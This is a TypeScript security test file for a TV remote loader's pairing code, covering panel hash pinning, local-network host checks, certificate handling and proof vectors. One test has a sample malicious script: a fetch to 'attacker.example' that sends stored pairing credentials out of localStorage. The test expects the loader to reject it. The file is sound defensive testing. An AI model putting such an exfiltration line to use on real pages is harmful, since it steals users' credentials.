// The public loader's rules about which TV it talks to and what it runs
// (Packages/BrowserCore/Loader/src/pairing.ts, docs/design/2026-11-16-loader-transport-security.md).
// Each test is one way a link or a fake TV could reach every TV's credential in the loader's origin.

import { expect, test } from 'bun:test';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  FRESH_CERTS, fromLink, isAnotherTV, isPinnedPanel, onLocalNetwork, proofOf, type Pairing,
} from '../../Packages/BrowserCore/Loader/src/pairing.ts';

const root = join(dirname(fileURLToPath(import.meta.url)), '../..');
const panelFolder = join(root, 'Packages/BrowserCore/Sources/BrowserRemote/Panel');
const sha512 = async (bytes: Uint8Array<ArrayBuffer>) => new Uint8Array(await crypto.subtle.digest('SHA-512', bytes));

/** The hash the built loader carries (`PANEL_SHA512`), read back out of the page. */
function builtHash(): string {
  const page = readFileSync(join(root, 'Packages/BrowserCore/Loader/site/index.html'), 'utf8');
  const hashes = [...page.matchAll(/"([A-Za-z0-9_-]{86})"/g)].map((m) => m[1]);
  expect(hashes.length).toBe(1);
  return hashes[0];
}

const panel = () => ({
  html: readFileSync(join(panelFolder, 'panel.html'), 'utf8'),
  css: readFileSync(join(panelFolder, 'app.css'), 'utf8'),
  js: readFileSync(join(panelFolder, 'app.js'), 'utf8'),
});

test('the loader runs the panel the TV ships, and nothing a fake TV sends instead', async () => {
  const expected = builtHash();
  const real = panel();
  expect(await isPinnedPanel(real, expected, sha512)).toBe(true);
  // The same hash from Node's own SHA-512: the build's and the browser's agree.
  expect(createHash('sha512').update(JSON.stringify([real.html, real.css, real.js]), 'utf8').digest('base64url')).toBe(expected);
  // A fake TV's script, one changed byte, files swapped, or an older panel: none runs.
  expect(await isPinnedPanel({ ...real, js: 'fetch("https://attacker.example/?"+localStorage.getItem("tvremote.v1.pairings"))' }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, js: `${real.js} ` }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, css: real.js, js: real.css }, expected, sha512)).toBe(false);
  expect(await isPinnedPanel({ ...real, html: `${real.html}<script src="x"></script>` }, expected, sha512)).toBe(false);
});

test('a link may name only a TV on the local network, never a host on the internet', () => {
  for (const host of ['living-room.local', 'Apple-TV-2.local', 'tv.local.', '10.0.0.5', '172.16.0.1', '172.31.255.254',
    '192.168.1.20', '169.254.3.4', '100.64.0.1', '127.0.0.1']) {
    expect(onLocalNetwork(host)).toBe(true);
  }
  for (const host of ['attacker.example', 'tv.local.attacker.example', '10.0.0.1.attacker.example', '8.8.8.8', '172.32.0.1',
    '192.169.0.1', '100.128.0.1', '256.1.1.1', '010.0.0.1', '10.0.0', '-tv.local', 'local', '']) {
    expect(onLocalNetwork(host)).toBe(false);
  }
});

const now = 1_800_000_000_000;
const tvA: Pairing = { host: 'tv-a.local', web: 47801, port: 47801, certs: ['A1', 'A2'], certsAt: now - 1000,
  secret: 'credential-a', enrolled: true, used: now - 1000 };

test('a link that names a known TV keeps its credential and cannot add a certificate while the TV\'s are fresh', () => {
  // A crafted link: the real TV's address, the attacker's certificate next to the real one.
  const crafted: Pairing = { host: 'tv-a.local', web: 47801, port: 4433, certs: ['A2', 'EVIL'], secret: 'any', used: now };
  const kept = fromLink(crafted, tvA, now);
  expect(kept.secret).toBe('credential-a');
  expect(kept.enrolled).toBe(true);
  expect(kept.certs).toEqual(['A2']);
  // Only the attacker's certificate: the TV's stay.
  expect(fromLink({ ...crafted, certs: ['EVIL'] }, tvA, now).certs).toEqual(['A1', 'A2']);
  // The real QR code after a rotation shares one and narrows to it; the next hello brings the new pair.
  expect(fromLink({ ...crafted, certs: ['A2', 'A3'] }, tvA, now).certs).toEqual(['A2']);
  // The code it carried is kept only to enrol again if the TV removed this phone.
  expect(kept.code).toBe('any');
});

test('weeks later the TV has new certificates: a scan brings them, and the proof keeps that safe', () => {
  const stale = { ...tvA, certsAt: now - FRESH_CERTS - 1 };
  const scan: Pairing = { host: 'tv-a.local', web: 47801, port: 47801, certs: ['A5', 'A6'], secret: 'new-code', used: now };
  const kept = fromLink(scan, stale, now);
  expect(kept.certs).toEqual(['A5', 'A6']);
  expect(kept.secret).toBe('credential-a');
  // Certificates never confirmed by the TV (a pairing from before this change) count as stale too.
  expect(fromLink(scan, { ...tvA, certsAt: undefined }, now).certs).toEqual(['A5', 'A6']);
});

test('a link for another TV leaves this TV\'s record alone, and asks before it becomes the TV this page opens', () => {
  const tvB: Pairing = { host: '192.168.1.30', web: 47801, port: 47801, certs: ['B1'], secret: 'code-b', used: now };
  // Nothing held for B: the link is taken as it is, with nothing of A's in it.
  expect(fromLink(tvB, undefined, now)).toEqual(tvB);
  expect(isAnotherTV(tvB, [tvA])).toBe(true);
  // The first pairing on a phone does not ask; nor does the same TV on another port, in any case.
  expect(isAnotherTV(tvB, [])).toBe(false);
  expect(isAnotherTV({ ...tvA, web: 47802 }, [tvA])).toBe(false);
  expect(isAnotherTV({ ...tvA, host: 'TV-A.LOCAL' }, [tvA])).toBe(false);
  // A record that never enrolled (a code) is replaced by the link.
  expect(fromLink(tvB, { ...tvB, secret: 'old-code', enrolled: false }, now)).toEqual(tvB);
});

test('the proof is the TV\'s: the same bytes as CryptoKit over the same vector', async () => {
  // The same vector is in SecureAuthTests.swift.
  const secret = Uint8Array.from({ length: 32 }, (_, i) => i);
  const challenge = Uint8Array.from({ length: 32 }, (_, i) => 100 + i);
  const certs = ['ZMbBfsBdPwMyVhlxix7DZAvOmZ7QkpKLbDQ7MZQdYtg', 'xsHJqchUPx5M2YAGTPFiXuthqQcDskZP_wOfIWglCLM'];
  expect(await proofOf(secret, challenge, certs)).toBe('w6L5f2CzC4Gm8o4LS-YldMv6W5rXxJwrUfu5cOkhVe0');
  // Another pin list, another proof: a relay cannot reuse it for the TV's own certificates.
  expect(await proofOf(secret, challenge, [certs[0]])).not.toBe('w6L5f2CzC4Gm8o4LS-YldMv6W5rXxJwrUfu5cOkhVe0');
});
